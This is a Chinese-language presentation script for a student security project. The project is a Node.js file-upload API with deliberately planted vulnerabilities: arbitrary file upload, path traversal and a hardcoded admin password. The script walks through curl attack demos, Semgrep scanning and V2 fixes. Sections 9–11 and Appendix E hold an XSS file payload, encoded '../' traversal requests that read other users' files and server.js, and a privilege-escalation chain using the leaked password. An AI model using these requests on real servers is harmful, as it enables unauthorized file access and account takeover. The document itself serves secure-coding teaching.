# 安全檔案上傳與存取控制系統 — 期末專題口試講稿

> **用途：** 配合簡報 `安全檔案上傳與存取控制系統_期末專題報告.pptx` 使用之完整講稿。  
> **建議時間：** 10～12 分鐘報告 + 3～5 分鐘 Demo + Q&A  
> **圖片路徑：** 本文件位於 `presentation/`，圖片引用 `../docs/images/`

## 目錄

| 部分 | 章節 | 內容 |
|------|------|------|
| 開場 | — | 專題簡介 |
| 第 1 部分 | §1～2 | 背景與動機 |
| 第 2 部分 | §3～7 | 開發方法、架構、API |
| 第 3 部分 | §8～12 | 三類 CWE 漏洞與 Demo |
| 第 4 部分 | §13～14 | ESLint、Semgrep 靜態分析 |
| 第 5 部分 | §15～19 | 修補、成果、限制、結論 |
| 附錄 | A～E | Q&A、名詞表、檔案對照、curl 速查 |

---

## 開場（約 30 秒）

各位教授、同學大家好。我是資訊工程系的學生，今天報告的期末專題題目是：

**「安全檔案上傳與存取控制系統」**

本專題以 Node.js Express 建立一個具**使用者登入與角色權限**的檔案上傳 REST API，示範如何利用 **Vibe Coding** 快速開發原型，再透過 **ESLint** 與 **Semgrep** 進行程式碼檢查與靜態安全分析，最後針對三類典型漏洞完成修補與驗證。

接下來我將依序說明：專題背景、開發流程、系統架構、安全漏洞、工具分析，以及修補成果。

---

## 第 1 部分：專題背景與研究動機

### （1）專題背景

**【講稿】**

現代 Web 應用幾乎都提供檔案上傳功能，例如作業繳交、大頭貼、文件分享等。然而，檔案上傳若實作不當，容易成為攻擊入口。OWASP 將不安全的上傳與存取控制列為高風險項目。

因此，「安全程式設計」課程常選擇檔案上傳作為實作題目：它功能簡單、易於 Demo，卻能涵蓋輸入驗證、路徑處理、身份驗證等多重安全議題。

**【重點條列】**

- Web 應用普遍需要檔案上傳
- 實作不當 → 資料外洩、系統入侵
- OWASP 列為高風險類別
- 適合做為安全程式設計教學題目

---

### （2）研究動機

**【講稿】**

近年 AI 輔助開發工具迅速普及，開發者可以用自然語言描述需求，快速生成 Express、Multer 等程式骨架。這種開發方式又稱 **Vibe Coding**，能大幅縮短開發時間。

但問題在於：AI 生成的程式碼**不一定安全**。它可能漏掉副檔名檢查、路徑驗證，甚至把密碼寫死在原始碼裡。

因此，本專題的研究動機是：**在 AI 加速開發的同時，如何仍維持可稽核、可掃描、可修補的安全流程？** 我們以最小可行原型回答這個問題。

**【重點條列】**

- AI 輔助開發提升效率，但可能引入漏洞
- 需要結合人工審查與自動化靜態分析
- 專題目標：演示完整「開發 → 檢測 → 修補 → 驗證」流程

**【專有名詞】**

| 名詞 | 說明 |
|------|------|
| **Vibe Coding** | 以自然語言與 AI 協作寫程式，強調快速迭代 |
| **Prototype（原型）** | 先求可執行、可展示，再逐步完善 |

---

## 第 2 部分：開發方法與系統設計

### （3）Vibe Coding 介紹

**【講稿】**

Vibe Coding 並非取代工程師，而是改變工作方式：開發者用自然語言描述「我要一個 Express 檔案上傳 API，有四個 endpoint」，AI 生成初始程式碼；開發者再負責審查、測試與安全把關。

本專題即採此方式，先由 AI 協助生成 Express + Multer 骨架，再人工植入三類教學用漏洞，形成 V1 漏洞版。

**【重點條列】**

- 自然語言 → AI 生成骨架
- 人類負責審查、測試、安全驗證
- 適合教學展示與快速原型

---

### （4）AI 輔助開發流程

**【講稿】**

本專題的開發流程可概括為五個步驟：

1. **需求描述** — 定義登入、檔案 API 與使用者目錄隔離  
2. **AI 生成** — 產生 Express + Multer + 登入驗證骨架  
3. **ESLint 檢查** — 確認程式品質與語法  
4. **Semgrep 掃描** — 以安全規則比對弱點模式  
5. **修補重測** — 開發 V2 修補版並驗證攻擊失效  

這形成「生成 → 審查 → 分析 → 修補」的閉環，符合 **Secure SDLC** 的精神。

**【重點條列】**

```
需求 → AI 生成 V1 → ESLint → Semgrep → 漏洞 Demo → V2 修補 → 再測試
```

**【專有名詞】**

| 名詞 | 說明 |
|------|------|
| **SDLC** | Software Development Life Cycle，軟體開發生命週期 |
| **Secure SDLC** | 在開發各階段嵌入安全活動 |

---

### （5）系統架構

**【配合圖片】**

![系統架構](../docs/images/architecture.png)

**【講稿】**

請看這張系統架構圖。本系統分為三層：

- **Client 層**：使用者先登入，再透過瀏覽器圖形介面或 curl 操作檔案  
- **Server 層**：Express 處理登入驗證（Bearer Token）與角色權限，Multer 負責檔案上傳  
- **Storage 層**：各使用者檔案存放於 `uploads/{username}/` 獨立目錄  

**【重點條列】**

| 元件 | 說明 |
|------|------|
| Express | HTTP 伺服器、登入與 REST 路由 |
| Session Token | 登入後核發，後續請求以 `Authorization: Bearer` 帶入 |
| Multer | 解析 multipart/form-data 上傳 |
| uploads/{username}/ | 各使用者獨立儲存目錄 |
| public/ | 圖形操作介面（含登入頁） |

---

### （6）API 設計

**【講稿】**

系統提供**登入驗證**與**檔案管理** API，外加圖形介面：

| 方法 | 路徑 | 說明 |
|------|------|------|
| POST | `/login` | 登入（`username`, `password`） |
| POST | `/logout` | 登出（需 Bearer Token） |
| GET | `/me` | 目前使用者資訊 |
| POST | `/upload` | 上傳至自己的目錄（**需登入**） |
| GET | `/files` | 列檔（使用者看自己；管理員看全部） |
| GET | `/download/:filePath` | 下載檔案（**需登入**） |
| DELETE | `/delete/:filePath` | 刪除檔案（**需登入**） |
| GET | `/` | 圖形化操作介面 |

**測試帳號：**

| 帳號 | 密碼 | 角色 | 權限 |
|------|------|------|------|
| alice | alice123 | 一般使用者 | 僅管理 `uploads/alice/` |
| bob | bob123 | 一般使用者 | 僅管理 `uploads/bob/` |
| admin | V1：原始碼外洩後取得（見 §11）；V2：`ADMIN_PASSWORD` | 管理員 | 管理所有使用者檔案 |

> **重要：** 所有檔案 API 皆需登入。未帶 Token 呼叫 `/upload` 會回傳 `{"error":"Unauthorized"}`。

**【專有名詞】**

| 名詞 | 說明 |
|------|------|
| **REST API** | 以 HTTP 方法操作資源的 API 設計風格 |
| **Bearer Token** | 登入後取得的憑證，放在 `Authorization` Header |
| **RBAC** | Role-Based Access Control，依角色（user/admin）授權 |
| **multipart/form-data** | 檔案上傳使用的 HTTP 編碼格式 |
| **Middleware** | 請求進入路由前執行的中介邏輯（如登入驗證、Multer） |

---

### （7）檔案上傳流程

**【配合圖片】**

![上傳流程](../docs/images/upload-flow.png)

**【講稿】**

檔案上傳的資料流如下：

1. 使用者以 **POST /login** 登入，取得 Bearer Token  
2. 帶 Token 以 **POST /upload** 提交 `multipart/form-data`，欄位名為 `file`  
3. **Multer** 將檔案寫入 `uploads/{username}/` 目錄  
4. **GET /files** 回傳該使用者可存取的檔案列表  
5. **GET /download/:filePath** 下載檔案（管理員格式為 `owner/filename`）  

V1 保留原始檔名；V2 加入白名單副檔名、重新命名與大小限制。

**【重點條列】**

```
登入 → 取得 Token → POST /upload → Multer 寫入 uploads/{username}/ → GET /files → GET /download
```

---

## 第 3 部分：安全風險分析

### （8）安全風險分析

**【講稿】**

在 V1 漏洞版中，我們故意保留三類典型漏洞，對應 OWASP 與 CWE 常見弱點分類：

| 漏洞 | CWE | 成因摘要 |
|------|-----|----------|
| 任意檔案上傳 | CWE-434 | 未限制危險副檔名 |
| 路徑穿越 | CWE-22 | 使用者輸入直接拼接路徑 |
| 硬編碼密鑰 | CWE-798 | 管理員密碼寫死在 USERS 物件 |

接下來我將分別說明這三類漏洞的原理、攻擊方式與修補策略。

**【專有名詞】**

| 名詞 | 說明 |
|------|------|
| **CWE** | Common Weakness Enumeration，通用弱點枚舉，標準化漏洞「類型」 |
| **CVE** | 特定產品中的具體漏洞實例（與 CWE 不同） |
| **OWASP** | 開放式 Web 應用安全專案，Web 安全參考框架 |

---

### （9）Arbitrary File Upload — 任意檔案上傳

**【講稿】**

**CWE-434** 指的是：系統允許上傳具有危險類型的檔案，且未進行適當驗證。

在 V1 中，Multer 只設定 `storage`，**沒有** `fileFilter`，也沒有副檔名白名單。攻擊者可以上傳 `evil.html`，內含 XSS 載荷：

```html
<script>alert('xss')</script>
```

若伺服器或 CDN 直接提供 `uploads/` 靜態存取，受害者開啟該 URL 就可能觸發跨站脚本攻擊，甚至上傳 Web Shell 取得伺服器控制權。

**【Demo 講解 — 可現場操作】**

1. 以 **alice** 登入（圖形介面或 curl）  
2. 上傳 `evil.html` → 成功寫入 `uploads/alice/`  

**curl 範例（需先登入）：**

```powershell
# 1. 登入（PowerShell 建議用 JSON 檔）
Set-Content -Path login.json -Value '{"username":"alice","password":"alice123"}' -Encoding utf8
curl.exe -s -X POST http://localhost:3000/login -H "Content-Type: application/json" --data-binary "@login.json"

# 2. 帶 Token 上傳（將 YOUR_TOKEN 換成上一步回傳的 token）
curl.exe -F "file=@evil.html" http://localhost:3000/upload -H "Authorization: Bearer YOUR_TOKEN"
```

> 若未登入直接 curl `/upload`，會回傳 `{"error":"Unauthorized"}`，這是正常行為。

**【修補方式（V2）】**

- 白名單副檔名：`.txt` `.pdf` `.png` `.jpg` `.jpeg`  
- Multer `fileFilter` 過濾  
- 2MB 大小上限  
- 上傳後重新命名（時間戳 + 安全字元）

---

### （10）Path Traversal — 路徑穿越

**【講稿】**

**CWE-22** 指的是：系統未將路徑限制在指定目錄內，攻擊者可用 `../` 存取上層目錄檔案。

V1 的下載路由概念如下：

```javascript
const base = req.user.role === 'admin' ? UPLOAD_DIR : userDir(req.user.username);
const full = path.join(base, filePath);  // filePath 來自使用者輸入
```

若一般使用者 **bob** 登入後，請求 `../../package.json`（URL 編碼為 `..%2F..%2Fpackage.json`），`path.join` 會穿越 `uploads/bob/` 目錄，讀取專案根目錄的 `package.json`。

更重要的是：**即使有使用者目錄隔離，`/files` 只顯示自己的檔案，下載路由仍可能讀取其他使用者的檔案。** 例如 bob 請求 `../alice/alice-secret.txt`，即可讀取 alice 上傳的私密檔——這比讀取 `package.json` 更能說明「存取控制被路徑穿越繞過」。

| 攻擊目標 | filePath 範例 | 意義 |
|----------|---------------|------|
| 其他使用者檔案 | `../alice/檔名` | 跨使用者資料外洩（口試推薦） |
| 專案根目錄 | `../../package.json` | 讀取系統／程式檔 |
| 管理員合法存取 | `alice/檔名`（admin 登入） | 設計允許，非漏洞 |

**【Demo 講解 — 建議流程：列表隔離 → 穿越讀取】**

**步驟 A：alice 上傳私密檔**

```powershell
Set-Content -Path login.json -Value '{"username":"alice","password":"alice123"}' -Encoding utf8
curl.exe -s -X POST http://localhost:3000/login -H "Content-Type: application/json" --data-binary "@login.json"
# 記下 alice 的 token
"alice private data" | Out-File -Encoding utf8 alice-secret.txt
curl.exe -F "file=@alice-secret.txt" http://localhost:3000/upload -H "Authorization: Bearer ALICE_TOKEN"
```

**步驟 B：bob 登入，列表看不到 alice 的檔**

```powershell
Set-Content -Path login.json -Value '{"username":"bob","password":"bob123"}' -Encoding utf8
curl.exe -s -X POST http://localhost:3000/login -H "Content-Type: application/json" --data-binary "@login.json"
curl.exe http://localhost:3000/files -H "Authorization: Bearer BOB_TOKEN"
```

此時列表**不應**出現 `alice-secret.txt`，看似檔案隔離正常。

**步驟 C：bob 用 Path Traversal 讀取 alice 的檔案**

```powershell
curl.exe "http://localhost:3000/download/..%2Falice%2Falice-secret.txt" -H "Authorization: Bearer BOB_TOKEN"
```

回應為 `alice private data`，證明 bob 可繞過列表隔離，讀取其他使用者檔案。同理可用 **DELETE** 刪除他人檔案。

**步驟 D（選用）：讀取專案根目錄檔案**

```powershell
# 讀 package.json（證明可穿越至 uploads 外；內含 main → server.js 路徑）
curl.exe "http://localhost:3000/download/..%2F..%2Fpackage.json" -H "Authorization: Bearer BOB_TOKEN"

# 依偵察結果讀 server.js（可接續 CWE-798，見 §11 方案 B）
curl.exe "http://localhost:3000/download/..%2F..%2Fv1-vulnerable%2Fserver.js" -H "Authorization: Bearer BOB_TOKEN"
```

**【口試講述重點】** 有登入、有目錄隔離不代表安全；**下載／刪除若未驗證路徑**，攻擊者仍可用 `../` 存取他人或上層目錄檔案。若讀到 `server.js`，還可能進一步取得管理員憑證（見 CWE-798）。

**【修補方式（V2）】**

- `path.basename()` 去除路徑成分  
- `path.resolve()` 解析絕對路徑  
- 驗證結果仍位於 `uploads/` 目錄前綴內  

---

### （11）Hardcoded Secret — 硬編碼密鑰

**【講稿】**

**CWE-798** 指的是：將密碼、API Key 等憑證直接寫在原始碼中。

V1 的 `USERS` 物件將管理員密碼硬編碼：

```javascript
admin: { password: 'admin-secret-2024', role: 'admin' },
```

系統已實作**角色型存取控制**：一般使用者（alice、bob）僅能管理 `uploads/{username}/` 內自己的檔案；管理員可檢視並管理所有使用者檔案。但管理員密碼寫死在程式碼中——一旦憑證外洩，攻擊者即可登入 admin 取得完整權限，**無需暴力破解**。

**【CWE-798 要證明什麼？】**

| 層次 | 要證明的重點 | 最貼近真實的說法 |
|------|--------------|------------------|
| **漏洞本質** | 密碼不該寫在原始碼裡 | 程式碼一旦外洩，admin 帳號等同後門 |
| **外洩後果** | 提權後可管理所有人檔案 | admin 登入 → `GET /files` 一次列出全部 |
| **開發階段防線** | 靜態掃描可提早發現 | Semgrep 規則 `hardcoded-admin-password-v1` |

**【攻擊者如何得知路徑？（回應「使用者怎麼知道專案結構」）】**

攻擊者**不必事先知道** `v1-vulnerable/server.js` 這條路徑，常見做法如下：

1. **公開原始碼（最常見、口試首選說明）**  
   開發者將專案推上 GitHub 且設為 Public，或 `.git` 目錄可被下載。攻擊者直接 clone／搜尋 repo，在 `server.js` 裡 grep 到 `admin-secret-2024`。**完全不需要猜目錄結構**，這也是 CWE-798 在業界最常見的案例。

2. **HTTP 偵察 + Path Traversal（本專題現場可演示的攻擊鏈）**  
   - 先讀 **`../../package.json`**：Node.js 專案幾乎一定在根目錄，路徑可預測，不需知道自訂資料夾名稱  
   - `package.json` 的 `"main"` 與 `scripts.start:v1` 會寫明入口為 **`v1-vulnerable/server.js`**  
   - 再依此路徑讀取 `server.js`，從 `USERS` 取得 admin 密碼  

   這是標準滲透流程：**先偵察（Reconnaissance）→ 再精準讀檔**，不是憑空猜路徑。

3. **字典／常見檔名掃描（口頭補充）**  
   攻擊者對 `../server.js`、`../app.js`、`../config.js`、`.env` 等常見路徑逐一嘗試，不需知道完整目錄樹。

> **口試演示原則：** CWE-798 **核心**是「硬編碼憑證 + 外洩後提權」。現場可用 **Semgrep 掃描結果** 或 **口頭說明 GitHub 外洩** 交代「密碼如何被發現」；若要做 HTTP 攻擊鏈，請走 **package.json → server.js** 兩步偵察，不要假設攻擊者一開始就知道 `v1-vulnerable/`。

**【Demo 講解 — 建議流程】**

**方案 A（口試主推：說清楚 + 展示後果）**

1. 口頭說明：「若此專案原始碼公開，攻擊者搜尋 `admin` 或 `password` 即可在 `USERS` 找到硬編碼密碼」
2. 執行 `npm.cmd run semgrep`，指出 `hardcoded-admin-password-v1` 命中 `server.js`
3. 以 **admin** 登入（密碼視為「已從外洩原始碼取得」）→ `GET /files` 展示可管理所有使用者檔案

**方案 B（進階：CWE-22 偵察鏈 → CWE-798 提權，約多 1 分鐘）**

**步驟 A：確認檔案隔離（鋪陳，可與 §10 合併）**

以 alice 上傳、bob 列表看不到 alice 檔案，說明表面隔離正常。

**步驟 B：bob 先讀 package.json（偵察）**

```powershell
Set-Content -Path login.json -Value '{"username":"bob","password":"bob123"}' -Encoding utf8
curl.exe -s -X POST http://localhost:3000/login -H "Content-Type: application/json" --data-binary "@login.json"
# 記下 bob 的 token

curl.exe "http://localhost:3000/download/..%2F..%2Fpackage.json" -H "Authorization: Bearer BOB_TOKEN"
```

回應中可見 `"main": "v1-vulnerable/server.js"`，得知伺服器入口檔路徑。

**步驟 C：bob 依偵察結果讀取 server.js**

```powershell
curl.exe "http://localhost:3000/download/..%2F..%2Fv1-vulnerable%2Fserver.js" -H "Authorization: Bearer BOB_TOKEN"
```

回應內容中可找到 `USERS` 物件內硬編碼的 `admin-secret-2024`。

**步驟 D：以 admin 登入，展示提權後果**

```powershell
Set-Content -Path login.json -Value '{"username":"admin","password":"admin-secret-2024"}' -Encoding utf8
curl.exe -s -X POST http://localhost:3000/login -H "Content-Type: application/json" --data-binary "@login.json"
# 記下 admin 的 token

curl.exe http://localhost:3000/files -H "Authorization: Bearer ADMIN_TOKEN"
```

`GET /files` 一次列出**所有使用者**的檔案（格式為 `owner/檔名`）。管理員亦可在圖形介面看見並刪除 alice、bob 的檔案。

**【口試講述重點】**

- CWE-798 的問題是**憑證寫死在程式碼**；登入介面本身沒有洩漏密碼
- **最真實的外洩方式**是公開 GitHub／原始碼倉庫外洩——攻擊者不需猜路徑，直接搜尋即可
- 若用 HTTP 演示：攻擊者**先讀可預測的 `package.json`**，從 `main` 欄位得知 `server.js` 位置，再讀檔——這是偵察後攻擊，不是開編輯器
- 取得 admin 後，`GET /files` 可一次掌握全部檔案清單，展示**提權後果**
- V2 改為環境變數 `ADMIN_PASSWORD`，即使原始碼外洩也不會帶走正式環境密碼

**【修補方式（V2）】**

- 管理員密碼改用 `process.env.ADMIN_PASSWORD`  
- 部署時由環境變數注入，不進入版本控制  

---

### （12）CWE 說明

**【配合圖片 — 修補前後對照】**

![漏洞修補比較](../docs/images/vuln-compare.png)

**【講稿】**

請看這張修補前後對照圖。左側 V1 漏洞版對應三個警告圖示；右側 V2 修補版對應三個防護機制。

CWE 的價值在於：提供**標準化弱點分類**，讓 Semgrep 規則、學術報告與業界漏洞資料庫能使用同一套語言。本專題三類漏洞分別對應：

- **CWE-434** — 任意檔案上傳  
- **CWE-22** — 路徑穿越  
- **CWE-798** — 硬編碼密鑰  

---

## 第 4 部分：靜態分析工具

### （13）ESLint 介紹

**【講稿】**

**ESLint** 是 JavaScript 的**程式碼品質**靜態檢查工具，設定檔為 `eslint.config.js`。

執行方式：

```powershell
npm.cmd run lint
```

ESLint 能偵測：語法錯誤、未使用變數、潛在 bug 等。通過時通常**無任何輸出**。

**重要觀念：** ESLint 通過 ≠ 程式安全。它**無法**發現 Path Traversal 這類業務邏輯漏洞。因此需要 Semgrep 等 **SAST** 工具補強。

**【專有名詞】**

| 名詞 | 說明 |
|------|------|
| **Lint / Linting** | 自動掃描程式碼問題的過程 |
| **Static Analysis** | 不執行程式，直接分析原始碼 |

---

### （14）Semgrep 介紹與掃描結果

**【講稿】**

**Semgrep** 是開源的 **SAST**（Static Application Security Testing，靜態應用安全測試）工具。

與 ESLint 不同，Semgrep 以 YAML 規則比對程式的 **AST（抽象語法樹）** 模式，能針對安全反模式設計規則。本專題在 `.semgrep.yml` 定義三條自訂規則，掃描 V1 原始碼預期命中 **4 項 findings**（`path-join-user-input` 在 download／delete 各命中一次）。

執行方式（首次需 `pip install semgrep`）：

```powershell
npm.cmd run semgrep
```

**【配合圖片】**

![Semgrep 掃描結果](../docs/images/scan-results.png)

| 規則 ID | 位置 | 對應 CWE |
|---------|------|----------|
| hardcoded-admin-password-v1 | `USERS` 物件（約第 20 行） | CWE-798 |
| multer-no-filefilter | multer 設定（約第 38 行） | CWE-434 |
| path-join-user-input | download／delete（約第 111、119 行） | CWE-22 |

掃描結果與人工 Code Review 一致。報告時可對照原始碼行號，向教授說明工具如何自動對應 CWE。此結果亦可用於 §11 CWE-798 方案 A 的現場演示。

---

## 第 5 部分：修補、成果與展望

### （15）漏洞修補前後比較

**【講稿】**

V2 修補版在**維持 API 介面不變**的前提下，完成以下修補：

| 項目 | V1 漏洞版 | V2 修補版 |
|------|-----------|-----------|
| 檔案類型 | 無限制 | 白名單 `.txt/.pdf/.png/.jpg/.jpeg` |
| 路徑處理 | 直接 `path.join` | `basename` + `resolve` 驗證 |
| 管理員密碼 | 硬編碼於 USERS | 環境變數 `ADMIN_PASSWORD` |
| 存取控制 | 登入 + 角色隔離目錄 | 登入 + 路徑與擁有者驗證 |
| 檔案大小 | 無限制 | 2 MB |
| Port | 3000 | 3001 |

**V2 驗證結果：**

| 攻擊 | V1 | V2 |
|------|----|----|
| 上傳 evil.html | 成功 | 拒絕 |
| 下載 `../alice/檔名`（bob 登入） | 讀到他人檔案 | Not found |
| 下載 `../../package.json`（bob 登入） | 洩漏內容 | Not found |
| alice／bob 檔案列表 | 各自隔離 | 隔離 + 路徑驗證 |
| 上傳 test-demo.txt | 成功 | 成功 |

---

### （16）安全開發生命週期（SDLC）

**【講稿】**

將本專題放入 **Secure SDLC** 框架：

| SDLC 階段 | 本專題對應活動 |
|-----------|----------------|
| 需求 | 定義登入、角色權限、檔案 API、使用者目錄隔離 |
| 設計 | REST 架構、`uploads/{username}/`、RBAC |
| 實作 | Vibe Coding 生成 V1 |
| 測試 | 圖形介面 + curl 功能與攻擊測試 |
| 安全分析 | ESLint + Semgrep + 人工審查 |
| 修補 | 開發 V2、回歸測試 |
| 部署 | 本機 Demo（教學原型） |

核心結論：**AI 加速實作，但 SAST 與 Code Review 不可省略。**

---

### （17）專題成果展示

**【講稿】**

本專題具體成果如下：

1. **可執行專案** — V1 / V2 雙版本，含登入與角色權限  
2. **REST API** — 登入、上傳、列表、下載、刪除  
3. **圖形介面** — 登入頁 + 檔案管理，`http://localhost:3000` 或 `:3001`  
4. **靜態分析設定** — `eslint.config.js`、`.semgrep.yml`  
5. **文件** — `README.md` 漏洞說明、`use.md` 測試指南  
6. **簡報** — 22 頁期末專題報告  

**【現場 Demo 建議 — 約 3 分鐘】**

| 步驟 | 操作 | 說明 |
|------|------|------|
| 1 | 開啟 http://localhost:3000 | alice／bob 登入上傳，展示檔案隔離 |
| 2 | 上傳 evil.html | 展示 CWE-434 |
| 3 | bob 列表隔離 → Path Traversal 讀 alice 檔案 | 展示 CWE-22（跨使用者） |
| 4 | `npm.cmd run semgrep` | 展示三類 CWE 掃描命中（§14） |
| 5 | admin 登入 → `GET /files` | 展示 CWE-798 提權後果（密碼來源口頭說明或 §11 偵察鏈） |
| 6 | 啟動 V2，重複攻擊 | 展示修補效果 |

---

### （18）研究限制

**【講稿】**

誠實說明本專題的限制：

- 僅**本機單機**部署，未涵蓋分散式儲存、雲端 Object Storage  
- 未實作 **HTTPS**、密碼雜湊（bcrypt）、**JWT** 等進階機制  
- Semgrep 規則為**教學用**，非 production 完整覆蓋  
- 未整合病毒掃描（ClamAV）、WAF、速率限制等  

本系統定位為**教學原型**，目的在演示安全開發流程，而非 production-ready 產品。

---

### （19）結論與未來展望

**【講稿】**

**結論：**

1. AI 輔助開發（Vibe Coding）可加速原型，但**不能取代安全審查**  
2. ESLint 把關程式品質；Semgrep 能自動對應 CWE 弱點模式  
3. 針對三類典型漏洞的最小修補，即可顯著降低風險  
4. 安全程式設計的核心：**假設所有輸入皆不可信，並用工具反覆驗證**

**未來展望：**

- 整合 ClamAV 病毒掃描與 Content-Type 雙重驗證  
- 導入 OAuth2 / JWT 完整身份驗證  
- CI/CD  pipeline 自動執行 Semgrep 與單元測試  
- Docker 容器化 + HTTPS 部署  

---

## 結語（約 20 秒）

**【講稿】**

以上是我的期末專題報告。本專題以精簡的檔案上傳 API，完整演示了 Vibe Coding 開發、ESLint 與 Semgrep 靜態分析、三類 CWE 漏洞攻擊，以及 V2 修補驗證的流程。

報告到此結束，感謝各位教授與同學的聆聽，歡迎提問。

---

## 附錄 A：Q&A 預備回答

**Q1：ESLint 和 Semgrep 有什麼差別？**  
A：ESLint 偏重 JavaScript 程式品質與風格；Semgrep 是 SAST 工具，以安全規則比對程式模式，能對應 CWE 弱點類型。兩者互補，不能互相取代。

**Q2：為什麼 V1 要故意留漏洞？**  
A：教學目的。若直接做安全版，無法演示攻擊、掃描命中與修補對照，口試也缺乏展示素材。

**Q3：Path Traversal 在 Linux 上一樣嗎？**  
A：原理相同。未驗證的路徑拼接在 Unix 環境同樣可用 `../` 讀取上層目錄。

**Q4：V2 就完全沒有安全問題了嗎？**  
A：不是。V2 只修補了三類教學用漏洞。production 環境仍需 HTTPS、完整身份驗證、日誌稽核、病毒掃描等。

**Q5：Vibe Coding 的風險是什麼？**  
A：AI 可能生成「能跑但不安全」的程式。開發者若不做審查與測試，容易把漏洞帶上線。

**Q6：curl 上傳出現 Unauthorized？**  
A：改版後所有檔案 API 需先登入。請先 `POST /login` 取得 token，再在請求加上 `Authorization: Bearer <token>`。圖形介面則需先登入再操作。

---

## 附錄 B：專有名詞總表

| 名詞 | 英文 | 說明 |
|------|------|------|
| REST API | Representational State Transfer | 以 HTTP 操作資源的 API 風格 |
| Express | — | Node.js Web 應用框架 |
| Multer | — | Express 的檔案上傳 middleware |
| Vibe Coding | — | AI 對話式輔助寫程式 |
| ESLint | — | JavaScript 程式品質靜態檢查 |
| Semgrep | — | 開源 SAST 安全掃描工具 |
| SAST | Static Application Security Testing | 靜態應用安全測試 |
| CWE | Common Weakness Enumeration | 通用弱點枚舉 |
| SDLC | Software Development Life Cycle | 軟體開發生命週期 |
| Bearer Token | — | 登入後取得的 HTTP 憑證 |
| RBAC | Role-Based Access Control | 依角色授權（user / admin） |
| Path Traversal | Directory Traversal | 路徑穿越，用 ../ 存取非授權目錄 |
| Hardcoded Secret | — | 密鑰寫死在原始碼 |
| Whitelist | — | 白名單，只允許明確列出的項目 |
| Environment Variable | — | 環境變數，執行時注入設定 |
| multipart/form-data | — | 檔案上傳的 HTTP 編碼格式 |
| AST | Abstract Syntax Tree | 抽象語法樹 |

---

## 附錄 C：專案檔案對照

| 檔案 | 用途 |
|------|------|
| `v1-vulnerable/server.js` | 漏洞版伺服器 |
| `v2-secure/server.js` | 修補版伺服器 |
| `public/index.html` | 圖形操作介面（含登入） |
| `eslint.config.js` | ESLint 設定 |
| `.semgrep.yml` | Semgrep 自訂規則 |
| `README.md` | 漏洞說明與 CWE 對照 |
| `use.md` | Demo 測試步驟 |
| `docs/images/*.png` | 報告用示意圖 |
| `presentation/*.pptx` | 期末簡報 |
| `presentation/rp.md` | 完整口試講稿 |
| `presentation/Report_Slides.md` | 報告用投影片（Markdown） |
| `scripts/run-semgrep.js` | Semgrep 啟動腳本（Windows PATH 相容） |

---

## 附錄 D：圖片一覽

| 圖片 | 路徑 | 使用時機 |
|------|------|----------|
| 系統架構 | `../docs/images/architecture.png` | §5 系統架構 |
| 上傳流程 | `../docs/images/upload-flow.png` | §7 檔案上傳流程 |
| 漏洞修補比較 | `../docs/images/vuln-compare.png` | §12 CWE 說明 |
| 掃描結果 | `../docs/images/scan-results.png` | §14 Semgrep 掃描結果 |

---

## 附錄 E：curl 指令速查（口試用）

> 完整步驟與講解見 **§9（CWE-434）**、**§10（CWE-22）**、**§11（CWE-798）**。PowerShell 建議用 `login.json`；所有檔案操作**必須先登入**。

```powershell
# 登入 alice
Set-Content -Path login.json -Value '{"username":"alice","password":"alice123"}' -Encoding utf8
curl.exe -s -X POST http://localhost:3000/login -H "Content-Type: application/json" --data-binary "@login.json"

# 上傳（替換 TOKEN）
curl.exe -F "file=@evil.html" http://localhost:3000/upload -H "Authorization: Bearer TOKEN"

# 列檔
curl.exe http://localhost:3000/files -H "Authorization: Bearer TOKEN"

# 路徑穿越 — 讀取其他使用者檔案（bob 登入，口試推薦）
curl.exe "http://localhost:3000/download/..%2Falice%2Falice-secret.txt" -H "Authorization: Bearer BOB_TOKEN"

# 路徑穿越 — 偵察：讀 package.json（得知 server.js 路徑）
curl.exe "http://localhost:3000/download/..%2F..%2Fpackage.json" -H "Authorization: Bearer BOB_TOKEN"

# 路徑穿越 — 依 package.json 的 main 欄位讀 server.js
curl.exe "http://localhost:3000/download/..%2F..%2Fv1-vulnerable%2Fserver.js" -H "Authorization: Bearer BOB_TOKEN"

# 管理員登入（密碼從外洩原始碼／上一步 server.js 取得）
Set-Content -Path login.json -Value '{"username":"admin","password":"admin-secret-2024"}' -Encoding utf8
curl.exe -s -X POST http://localhost:3000/login -H "Content-Type: application/json" --data-binary "@login.json"

# 管理員一次列出所有使用者檔案
curl.exe http://localhost:3000/files -H "Authorization: Bearer ADMIN_TOKEN"
```

V2 將 Port 改為 **3001**，並先設定 `$env:ADMIN_PASSWORD = "你的密碼"`。
